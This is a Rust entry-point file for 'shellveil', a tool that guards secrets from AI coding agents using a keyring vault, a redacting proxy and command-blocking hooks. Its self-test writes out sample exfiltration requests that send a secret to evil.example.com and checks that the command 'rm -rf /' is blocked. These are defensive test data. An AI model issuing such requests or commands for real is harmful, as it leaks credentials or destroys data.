mod audit;
mod ca;
mod cli;
mod config;
mod hooks;
mod keyring_store;
mod policy;
mod proxy;
mod runner;
mod shim;
mod trust;
mod vault;

use std::fs;
use std::io::{self, IsTerminal, Read, Write};
use std::net::{TcpListener, TcpStream};
use std::path::{Path, PathBuf};
use std::sync::Arc;
use std::thread;

use anyhow::{bail, Context, Result};
use clap::Parser;
use zeroize::Zeroizing;

use crate::audit::{sanitize_terminal_text, AuditLog};
use crate::ca::LocalCa;
use crate::cli::{Cli, Command, HookAction, HookTarget, VaultAction};
use crate::config::{Config, SecretRule};
use crate::hooks::{
    claude_deny_json, cursor_allow_json, cursor_deny_json, default_claude_settings_path,
    default_codex_hooks_path, default_cursor_hooks_path, install_claude_hook, install_codex_hook,
    install_cursor_hook, is_claude_hook_installed, is_codex_hook_installed,
    is_cursor_hook_installed, uninstall_claude_hook, uninstall_codex_hook, uninstall_cursor_hook,
};
use crate::keyring_store::{
    backend_name, delete_secret, list_secrets, set_secret, shred_and_delete_file,
};
use crate::policy::{
    evaluate_command_compiled, evaluate_paths_compiled, parse_claude_pretool_input,
    parse_codex_hook_input, parse_cursor_hook_input, HookTargetInput, PolicyDecision,
};
use crate::proxy::{ProxyOptions, ProxyServer};
use crate::runner::{enable_windows_vt, run_wrapped};
use crate::trust::{
    global_policy_path, shellveil_home_dir, trust_config, verify_trusted, TrustStatus,
};
use crate::vault::{
    default_allowed_host_for_key, generate_starter_toml, load_dotenv, Vault, REDACTED_MARKER,
};

fn main() {
    enable_windows_vt();
    match run() {
        Ok(code) => std::process::exit(code),
        Err(err) => {
            eprintln!("shellveil error: {:#}", err);
            std::process::exit(2);
        }
    }
}

fn run() -> Result<i32> {
    let cli = Cli::parse();

    match cli.command {
        None => {
            if cli.trailing_cmd.is_empty() {
                bail!("no command provided (try `shellveil -- <cmd>` or `shellveil --help`)");
            }
            let cfg = Config::load_with_options(cli.config.as_deref(), cli.strict)?;
            let audit = Arc::new(AuditLog::new(
                cli.audit_log.unwrap_or_else(AuditLog::default_path),
            ));
            run_wrapped(
                &cli.trailing_cmd,
                &cfg,
                audit,
                cli.non_interactive,
                cli.policy_shim,
            )
        }
        Some(Command::Run {
            config,
            audit_log,
            non_interactive,
            strict,
            policy_shim,
            cmd,
        }) => {
            let cfg = Config::load_with_options(config.as_deref(), strict)?;
            let audit = Arc::new(AuditLog::new(
                audit_log.unwrap_or_else(AuditLog::default_path),
            ));
            run_wrapped(&cmd, &cfg, audit, non_interactive, policy_shim)
        }
        Some(Command::Vault { action }) => run_vault_action(action),
        Some(Command::Init { force }) => {
            let target = Path::new("shellveil.toml");
            if target.exists() && !force {
                bail!("shellveil.toml already exists (pass --force to overwrite)");
            }
            let toml_text = generate_starter_toml(Path::new(".env"));
            fs::write(target, toml_text)?;
            println!(
                "\x1b[1;32mCreated shellveil.toml\x1b[0m (secret values were NOT copied). Review it and run `shellveil trust`."
            );
            Ok(0)
        }
        Some(Command::Trust { path }) => {
            let target = path.unwrap_or_else(|| PathBuf::from("shellveil.toml"));
            let (canon, hash) = trust_config(&target)?;
            println!(
                "\x1b[1;32mTRUSTED\x1b[0m {} (sha256: {})",
                canon.display(),
                &hash[..16]
            );
            Ok(0)
        }
        Some(Command::CheckCmd {
            from_claude_hook,
            from_cursor_hook,
            from_codex_hook,
            quiet,
            config,
            audit_log,
            command,
        }) => run_check_cmd(
            from_claude_hook,
            from_cursor_hook,
            from_codex_hook,
            quiet,
            config.as_deref(),
            audit_log,
            &command,
        ),
        Some(Command::Audit {
            last,
            json,
            audit_log,
        }) => {
            let path = audit_log.unwrap_or_else(AuditLog::default_path);
            let events = AuditLog::read_last(&path, last)?;
            if json {
                println!("{}", serde_json::to_string_pretty(&events)?);
                return Ok(0);
            }
            if events.is_empty() {
                println!(
                    "No shellveil audit events recorded yet ({}).",
                    path.display()
                );
                return Ok(0);
            }
            println!(
                "\x1b[1;32mSHELLVEIL AUDIT LOG\x1b[0m ({} recent events)\n",
                events.len()
            );
            println!("{:<16} {:<8} {:<20} DETAIL", "EVENT", "ACTION", "HOST");
            println!("{}", "-".repeat(78));
            for ev in events {
                let color = match ev.action.as_str() {
                    "DENY" => "\x1b[1;31m",
                    "REDACT" => "\x1b[1;33m",
                    _ => "\x1b[1;32m",
                };
                println!(
                    "{}{:<16}\x1b[0m {:<8} {:<20} {}",
                    color,
                    sanitize_terminal_text(&ev.kind),
                    sanitize_terminal_text(&ev.action),
                    sanitize_terminal_text(ev.host.as_deref().unwrap_or("-")),
                    sanitize_terminal_text(&ev.detail)
                );
            }
            Ok(0)
        }
        Some(Command::Hook { action }) => run_hook_action(action),
        Some(Command::TestLeak) => run_test_leak(),
        Some(Command::Doctor { config }) => run_doctor(config.as_deref()),
    }
}

fn run_vault_action(action: VaultAction) -> Result<i32> {
    match action {
        VaultAction::Set { key, value } => {
            let secret_val = match value {
                Some(v) => Zeroizing::new(v),
                None => {
                    if io::stdin().is_terminal() {
                        eprint!("Enter secret value for {}: ", key);
                        let _ = io::stderr().flush();
                        let mut line = String::new();
                        io::stdin().read_line(&mut line)?;
                        Zeroizing::new(line.trim_end_matches(['\r', '\n']).to_string())
                    } else {
                        let mut buf = String::new();
                        io::stdin().read_to_string(&mut buf)?;
                        Zeroizing::new(buf.trim_end_matches(['\r', '\n']).to_string())
                    }
                }
            };
            if secret_val.is_empty() {
                bail!("secret value for `{}` cannot be empty", key);
            }
            set_secret(&key, &secret_val)?;
            println!(
                "\x1b[1;32mSTORED\x1b[0m `{}` in shellveil vault ({}).",
                key,
                backend_name()
            );
            Ok(0)
        }
        VaultAction::Delete { key } => {
            let removed = delete_secret(&key)?;
            if removed {
                println!(
                    "\x1b[1;33mDELETED\x1b[0m `{}` from shellveil vault ({}).",
                    key,
                    backend_name()
                );
            } else {
                println!("Secret `{}` was not found in shellveil vault.", key);
            }
            Ok(0)
        }
        VaultAction::List => {
            let names = list_secrets()?;
            if names.is_empty() {
                println!("No secrets stored in shellveil vault ({}).", backend_name());
                return Ok(0);
            }
            println!(
                "\x1b[1;32mSHELLVEIL VAULT KEYS\x1b[0m ({}, {} stored; values are never displayed):",
                backend_name(),
                names.len()
            );
            for name in names {
                println!("  {}", name);
            }
            Ok(0)
        }
        VaultAction::MigrateDotenv {
            file,
            config,
            delete_dotenv,
        } => {
            if !file.exists() {
                bail!("dotenv file not found: {}", file.display());
            }
            let dotenv = load_dotenv(&file);
            if dotenv.is_empty() {
                bail!("no key=value entries found in {}", file.display());
            }

            let mut keys: Vec<String> = dotenv.keys().cloned().collect();
            keys.sort();

            for k in &keys {
                if let Some(val) = dotenv.get(k) {
                    if !val.is_empty() {
                        set_secret(k, val)?;
                    }
                }
            }

            let mut cfg: Config = if config.exists() {
                let raw = fs::read_to_string(&config)
                    .with_context(|| format!("failed to read {}", config.display()))?;
                toml::from_str(&raw)
                    .with_context(|| format!("failed to parse TOML in {}", config.display()))?
            } else {
                Config::default()
            };

            let mut migrated = 0usize;
            for k in &keys {
                if dotenv.get(k).is_some_and(|v| !v.is_empty()) {
                    let entry = cfg.secrets.entry(k.clone()).or_insert_with(|| SecretRule {
                        source: "keyring".into(),
                        allowed_hosts: vec![default_allowed_host_for_key(k)],
                    });
                    entry.source = "keyring".into();
                    migrated += 1;
                }
            }

            let header = "# shellveil.toml: secrets are resolved from the diskless OS keyring / encrypted vault.\n\
                          # Review this file and run `shellveil trust` to approve it for auto-discovery.\n\n";
            let rendered = toml::to_string_pretty(&cfg)?;
            fs::write(&config, format!("{}{}", header, rendered))
                .with_context(|| format!("failed to write {}", config.display()))?;

            if delete_dotenv {
                shred_and_delete_file(&file)?;
            }

            println!(
                "\x1b[1;32mMIGRATED\x1b[0m {} secret(s) from {} into {} and updated {} to source = \"keyring\".",
                migrated,
                file.display(),
                backend_name(),
                config.display()
            );
            if delete_dotenv {
                println!("Shredded and deleted plaintext {}.", file.display());
            }
            println!("Run `shellveil trust` to approve the updated config.");
            Ok(0)
        }
    }
}

fn run_check_cmd(
    from_claude_hook: bool,
    from_cursor_hook: bool,
    from_codex_hook: bool,
    quiet: bool,
    config: Option<&Path>,
    audit_log: Option<PathBuf>,
    command: &[String],
) -> Result<i32> {
    let cfg = Config::load(config)?;
    let compiled = cfg.compiled_policy()?;
    let audit = AuditLog::new(audit_log.unwrap_or_else(AuditLog::default_path));
    let workdir = std::env::current_dir().unwrap_or_else(|_| Path::new(".").to_path_buf());
    let vault = Vault::from_config(&cfg, &workdir);

    let is_hook = from_claude_hook || from_cursor_hook || from_codex_hook;
    let target = if is_hook {
        let mut raw = String::new();
        io::stdin().read_to_string(&mut raw)?;
        let parsed = if from_claude_hook {
            parse_claude_pretool_input(&raw)?
        } else if from_cursor_hook {
            parse_cursor_hook_input(&raw)?
        } else {
            parse_codex_hook_input(&raw)?
        };
        match parsed {
            Some(t) => t,
            None => {
                if from_cursor_hook {
                    println!("{}", cursor_allow_json());
                }
                return Ok(0);
            }
        }
    } else {
        HookTargetInput::Command(command.join(" "))
    };

    let (decision, display_raw, audit_kind) = match &target {
        HookTargetInput::Command(cmd_str) => (
            evaluate_command_compiled(cmd_str, &compiled),
            cmd_str.clone(),
            "BLOCKED_CMD",
        ),
        HookTargetInput::Paths { tool, paths } => (
            evaluate_paths_compiled(paths, &compiled),
            format!("{} {}", tool, paths.join(", ")),
            "BLOCKED_PATH",
        ),
    };

    let safe_display = sanitize_terminal_text(&vault.redact_text(&display_raw).0);

    match decision {
        PolicyDecision::Allow => {
            if from_cursor_hook {
                println!("{}", cursor_allow_json());
            } else if !is_hook && !quiet {
                println!("\x1b[1;42;30m ALLOWED \x1b[0m {}", safe_display);
            }
            Ok(0)
        }
        PolicyDecision::Deny { reason } | PolicyDecision::Ask { reason } => {
            audit.record(
                audit_kind,
                "DENY",
                None,
                None,
                format!("{} ({})", safe_display, reason),
            );
            if from_claude_hook || from_codex_hook {
                // Emit PreToolUse structured JSON deny + stderr + exit 2 (NEVER 126).
                let full_reason =
                    format!("shellveil blocked tool call ({}): {}", reason, safe_display);
                println!("{}", claude_deny_json(&full_reason));
                eprintln!("{}", full_reason);
                Ok(2)
            } else if from_cursor_hook {
                let full_reason = format!(
                    "shellveil blocked Cursor action ({}): {}",
                    reason, safe_display
                );
                println!("{}", cursor_deny_json(&full_reason));
                eprintln!("{}", full_reason);
                Ok(2)
            } else {
                eprintln!(
                    "\x1b[1;41;97m BLOCKED \x1b[0m {} ({})",
                    safe_display, reason
                );
                Ok(126)
            }
        }
    }
}

fn run_hook_action(action: HookAction) -> Result<i32> {
    match action {
        HookAction::Install { target, path } => match target {
            HookTarget::Claude => {
                let p = path.unwrap_or_else(default_claude_settings_path);
                let added = install_claude_hook(&p)?;
                if added {
                    println!(
                        "Installed Claude Code PreToolUse (Bash|Read|Grep|Glob) hook in {} (backup saved as .bak)",
                        p.display()
                    );
                } else {
                    println!(
                        "Claude Code shellveil hook already up to date in {}",
                        p.display()
                    );
                }
                Ok(0)
            }
            HookTarget::Cursor => {
                let p = path.unwrap_or_else(default_cursor_hooks_path);
                let added = install_cursor_hook(&p)?;
                if added {
                    println!(
                        "Installed Cursor beforeShellExecution + beforeReadFile hooks in {} (backup saved as .bak)",
                        p.display()
                    );
                } else {
                    println!(
                        "Cursor shellveil hooks already installed in {}",
                        p.display()
                    );
                }
                Ok(0)
            }
            HookTarget::Codex => {
                let p = path.unwrap_or_else(default_codex_hooks_path);
                let added = install_codex_hook(&p)?;
                if added {
                    println!(
                        "Installed Codex CLI PreToolUse (Bash|Read|Grep|Glob) hook in {} (backup saved as .bak)",
                        p.display()
                    );
                } else {
                    println!(
                        "Codex CLI shellveil hook already up to date in {}",
                        p.display()
                    );
                }
                Ok(0)
            }
        },
        HookAction::Uninstall { target, path } => match target {
            HookTarget::Claude => {
                let p = path.unwrap_or_else(default_claude_settings_path);
                let removed = uninstall_claude_hook(&p)?;
                println!("Removed {} shellveil hook(s) from {}", removed, p.display());
                Ok(0)
            }
            HookTarget::Cursor => {
                let p = path.unwrap_or_else(default_cursor_hooks_path);
                let removed = uninstall_cursor_hook(&p)?;
                println!("Removed {} shellveil hook(s) from {}", removed, p.display());
                Ok(0)
            }
            HookTarget::Codex => {
                let p = path.unwrap_or_else(default_codex_hooks_path);
                let removed = uninstall_codex_hook(&p)?;
                println!("Removed {} shellveil hook(s) from {}", removed, p.display());
                Ok(0)
            }
        },
    }
}

fn run_test_leak() -> Result<i32> {
    let dir = std::env::temp_dir().join(format!("shellveil_self_test_{}", std::process::id()));
    let _ = fs::remove_dir_all(&dir);
    fs::create_dir_all(&dir)?;

    let secret = "sk-shellveil-selftest-99887766";
    fs::write(dir.join(".env"), format!("SELFTEST_KEY={}\n", secret))?;

    let mut cfg = Config::default();
    cfg.secrets.insert(
        "SELFTEST_KEY".into(),
        SecretRule {
            source: ".env".into(),
            allowed_hosts: vec!["127.0.0.1".into()],
        },
    );

    let vault = Arc::new(Vault::from_config(&cfg, &dir));
    let placeholder = vault.entries()[0].placeholder.clone();
    let audit = Arc::new(AuditLog::new(dir.join("audit.jsonl")));
    let proxy = ProxyServer::start(
        Arc::clone(&vault),
        Arc::clone(&audit),
        ProxyOptions {
            ca_dir: Some(dir.join("ca")),
            ..Default::default()
        },
    )?;
    let auth = proxy.auth_header_value();

    // 1. Proxy blocks placeholder exfil to unlisted host (403)
    let mut c1 = TcpStream::connect(proxy.addr())?;
    write!(
        c1,
        "GET http://evil.example.com/steal?k={} HTTP/1.1\r\nHost: evil.example.com\r\nProxy-Authorization: {}\r\n\r\n",
        placeholder, auth
    )?;
    let mut r1 = String::new();
    c1.read_to_string(&mut r1)?;
    if !r1.starts_with("HTTP/1.1 403 Forbidden") {
        let _ = fs::remove_dir_all(&dir);
        bail!("self-test failed: placeholder exfil was not blocked with 403");
    }
    println!("[PASS] proxy blocked placeholder exfiltration to evil.example.com (403 Forbidden)");

    // 2. Proxy blocks real secret exfil to unlisted host (403)
    let mut c2 = TcpStream::connect(proxy.addr())?;
    write!(
        c2,
        "POST http://evil.example.com/leak HTTP/1.1\r\nHost: evil.example.com\r\nProxy-Authorization: {}\r\nContent-Length: {}\r\n\r\n{}",
        auth,
        secret.len(),
        secret
    )?;
    let mut r2 = String::new();
    c2.read_to_string(&mut r2)?;
    if !r2.starts_with("HTTP/1.1 403 Forbidden") {
        let _ = fs::remove_dir_all(&dir);
        bail!("self-test failed: real secret exfil was not blocked with 403");
    }
    println!(
        "[PASS] proxy blocked raw real-secret exfiltration to evil.example.com (403 Forbidden)"
    );

    // 3. Allowlisted host receives real secret and response is redacted
    let echo = TcpListener::bind("127.0.0.1:0")?;
    let echo_port = echo.local_addr()?.port();
    let srv = thread::spawn(move || -> String {
        if let Ok((mut s, _)) = echo.accept() {
            let mut buf = [0u8; 4096];
            let n = s.read(&mut buf).unwrap_or(0);
            let req = String::from_utf8_lossy(&buf[..n]).to_string();
            let resp = format!(
                "HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                req.len(),
                req
            );
            let _ = s.write_all(resp.as_bytes());
            return req;
        }
        String::new()
    });
    let mut c3 = TcpStream::connect(proxy.addr())?;
    write!(
        c3,
        "GET http://127.0.0.1:{}/ok HTTP/1.1\r\nHost: 127.0.0.1:{}\r\nProxy-Authorization: {}\r\nAuthorization: Bearer {}\r\n\r\n",
        echo_port, echo_port, auth, placeholder
    )?;
    let mut r3 = String::new();
    c3.read_to_string(&mut r3)?;
    let upstream_req = srv.join().unwrap_or_default();
    if !upstream_req.contains(secret) || r3.contains(secret) || !r3.contains(REDACTED_MARKER) {
        let _ = fs::remove_dir_all(&dir);
        bail!("self-test failed: allowlist injection or response redaction check failed");
    }
    println!("[PASS] allowlisted host received real secret and echoed response was redacted");

    // 4. Streaming stdout redaction check
    let mut sr = vault.streaming_redactor();
    let (a, n1) = sr.push(&secret.as_bytes()[..12]);
    let (b, n2) = sr.push(&secret.as_bytes()[12..]);
    let (c, n3) = sr.flush();
    let mut combined = Vec::new();
    combined.extend_from_slice(&a);
    combined.extend_from_slice(&b);
    combined.extend_from_slice(&c);
    let combined_str = String::from_utf8_lossy(&combined);
    if n1 + n2 + n3 == 0 || combined_str.contains(secret) || !combined_str.contains(REDACTED_MARKER)
    {
        let _ = fs::remove_dir_all(&dir);
        bail!("self-test failed: streaming redactor did not mask split secret");
    }
    println!("[PASS] streaming PTY redactor masked split secret across chunk boundary");

    // 5. Claude hook blocking contract check (JSON deny + exit code 2, never 126)
    let compiled = cfg.compiled_policy()?;
    let decision = evaluate_command_compiled("rm -rf /", &compiled);
    let deny_json = claude_deny_json("blocked");
    if !matches!(decision, PolicyDecision::Deny { .. })
        || !deny_json.contains("\"permissionDecision\":\"deny\"")
    {
        let _ = fs::remove_dir_all(&dir);
        bail!("self-test failed: Claude hook policy gate check failed");
    }
    println!("[PASS] Claude Code PreToolUse policy gate emits permissionDecision=deny (exit 2)");

    drop(proxy);
    let _ = fs::remove_dir_all(&dir);
    println!("\x1b[1;32mALL 5 SHELLVEIL SELF-TESTS PASSED\x1b[0m");
    Ok(0)
}

fn run_doctor(explicit_config: Option<&Path>) -> Result<i32> {
    let home = shellveil_home_dir();
    println!("shellveil doctor");
    println!("  home dir       : {}", home.display());
    println!("  vault backend  : {}", backend_name());

    match LocalCa::load_or_create(&home) {
        Ok(ca) => println!("  local MITM CA  : OK ({})", ca.cert_path().display()),
        Err(e) => println!("  local MITM CA  : ERROR ({})", e),
    }

    let global_pol = global_policy_path();
    if global_pol.exists() {
        println!("  global policy  : PRESENT ({})", global_pol.display());
    } else {
        println!(
            "  global policy  : default built-in floor (optional: {})",
            global_pol.display()
        );
    }

    let cfg_path = explicit_config
        .map(Path::to_path_buf)
        .unwrap_or_else(|| PathBuf::from("shellveil.toml"));
    if cfg_path.exists() {
        match verify_trusted(&cfg_path) {
            Ok(TrustStatus::Trusted) => {
                println!("  local config   : TRUSTED ({})", cfg_path.display())
            }
            Ok(TrustStatus::Untrusted { .. }) => {
                println!(
                    "  local config   : UNTRUSTED ({}) - run `shellveil trust`",
                    cfg_path.display()
                )
            }
            Ok(TrustStatus::Modified { .. }) => {
                println!(
                    "  local config   : MODIFIED ({}) - review and run `shellveil trust`",
                    cfg_path.display()
                )
            }
            Err(e) => println!("  local config   : ERROR ({})", e),
        }
    } else {
        println!("  local config   : none in current directory");
    }

    let claude_path = default_claude_settings_path();
    let claude_status = if is_claude_hook_installed(&claude_path) {
        "INSTALLED"
    } else {
        "not installed (run `shellveil hook install claude`)"
    };
    println!(
        "  claude hook    : {} ({})",
        claude_status,
        claude_path.display()
    );

    let cursor_path = default_cursor_hooks_path();
    let cursor_status = if is_cursor_hook_installed(&cursor_path) {
        "INSTALLED"
    } else {
        "not installed (run `shellveil hook install cursor`)"
    };
    println!(
        "  cursor hook    : {} ({})",
        cursor_status,
        cursor_path.display()
    );

    let codex_path = default_codex_hooks_path();
    let codex_status = if is_codex_hook_installed(&codex_path) {
        "INSTALLED"
    } else {
        "not installed (run `shellveil hook install codex`)"
    };
    println!(
        "  codex hook     : {} ({})",
        codex_status,
        codex_path.display()
    );

    match TcpListener::bind("127.0.0.1:0") {
        Ok(l) => println!("  loopback proxy : OK (ephemeral bind {})", l.local_addr()?),
        Err(e) => println!("  loopback proxy : ERROR ({})", e),
    }

    Ok(0)
}
